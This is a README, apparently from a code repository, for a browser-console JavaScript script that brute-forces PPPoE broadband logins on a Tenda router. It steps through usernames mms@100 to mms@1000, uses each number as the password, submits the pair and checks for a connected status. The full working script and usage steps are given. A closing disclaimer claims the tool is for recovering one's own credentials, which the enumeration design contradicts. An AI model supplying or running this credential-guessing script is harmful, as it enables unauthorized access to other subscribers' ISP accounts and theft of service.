# Tenda Router PPPoE Automation Tool 🚀

A lightweight automation utility designed to streamline the process of testing and verifying sequential PPPoE broadband credentials (Username/User ID and Password) on Tenda routers via browser developer tools.

## 📌 Overview
When dealing with broadband accounts managed via sequential numbering schemes (e.g., `mms@100` through `mms@1000`), manual entry is time-consuming. This script automates the DOM interaction, value injection, and event dispatching directly inside the router configuration interface to rapidly identify active subscription credentials.

---

## ⚙️ How It Works

1. **DOM Targeting:** Dynamically scans the router's settings page to locate the PPPoE username and password input elements.
2. **Sequential Iteration:** Loops through a specified numerical range (e.g., `100` to `1000`), appending the number to a fixed prefix (`mms@`) for the username and using it directly as the authentication password.
3. **Event Dispatching:** Triggers native JavaScript `input` and `change` events so the router's internal firmware framework registers the dynamic updates.
4. **Delay Buffer:** Implements a controlled asynchronous delay between iterations to prevent overwhelming the router's local web server or authentication daemon.

---

## 🛠️ Usage Instructions

1. Log into your Tenda router administrative portal (typically `192.168.0.1`).
2. Navigate to the **Internet Settings** section and ensure **PPPoE** connection type is selected.
3. Open your browser's Developer Tools by pressing **F12** (or right-clicking and selecting **Inspect**).
4. Switch to the **Console** tab.
5. Paste the automation script below into the console and press **Enter**:

```javascript
async function checkCredentials(start = 100, end = 1000, delayMs = 6000) {
  function findContext() {
    const docs = [document];
    document.querySelectorAll("iframe").forEach((frame) => {
      try {
        if (frame.contentDocument) docs.push(frame.contentDocument);
      } catch (e) {}
    });

    for (const doc of docs) {
      const inputs = Array.from(
        doc.querySelectorAll('input[type="text"], input[type="password"]')
      ).filter((el) => el.offsetParent !== null);

      const userInput =
        inputs.find((el) =>
          (el.name || el.id || el.placeholder || "")
            .toLowerCase()
            .match(/user|usr|pppoe.*name|account/)
        ) || inputs[0];

      const passInput =
        inputs.find(
          (el) =>
            el !== userInput &&
            (el.type === "password" ||
              (el.name || el.id || el.placeholder || "")
                .toLowerCase()
                .match(/pwd|pass|secret/))
        ) || inputs[1];

      const okBtn = Array.from(
        doc.querySelectorAll('button, input[type="button"], input[type="submit"], a')
      ).find((el) =>
        (el.innerText || el.value || "").trim().toLowerCase() === "ok"
      );

      if (userInput && passInput) {
        return { doc, userInput, passInput, okBtn };
      }
    }
    return null;
  }

  for (let i = start; i <= end; i++) {
    const ctx = findContext();
    if (!ctx) {
      console.log("Could not find PPPoE username/password fields. Check that PPPoE is selected.");
      return;
    }

    const { doc, userInput, passInput, okBtn } = ctx;
    const userVal = `mms@${i}`;
    const passVal = `${i}`;

    userInput.focus();
    userInput.value = userVal;
    userInput.dispatchEvent(new Event("input", { bubbles: true }));
    userInput.dispatchEvent(new Event("change", { bubbles: true }));
    userInput.dispatchEvent(new Event("blur", { bubbles: true }));

    passInput.focus();
    passInput.value = passVal;
    passInput.dispatchEvent(new Event("input", { bubbles: true }));
    passInput.dispatchEvent(new Event("change", { bubbles: true }));
    passInput.dispatchEvent(new Event("blur", { bubbles: true }));

    console.log(`Testing [${i}/${end}]: ${userVal} / ${passVal}`);

    if (okBtn) {
      okBtn.click();
    } else {
      console.log("OK button not auto-detected; click OK manually if needed.");
    }

    await new Promise((r) => setTimeout(r, delayMs));

    const pageText = doc.body.innerText || "";
    if (/connected\.?\s*you can access the internet/i.test(pageText)) {
      console.log(`MATCH FOUND -> Username: ${userVal} | Password: ${passVal}`);
      break;
    }
  }

  console.log("Done.");
}

// Tip: Test a smaller range first, e.g. checkCredentials(100, 120, 6000)
checkCredentials(100, 1000, 6000);
```

6. Monitor the console logs and the router's **Connection Status** indicator until successful authentication is achieved.

---

## 🔒 Disclaimer
This script is intended strictly for administrative management and recovery of your own authorized broadband credentials on your local network equipment. Ensure compliance with your local Internet Service Provider (ISP) terms of service.
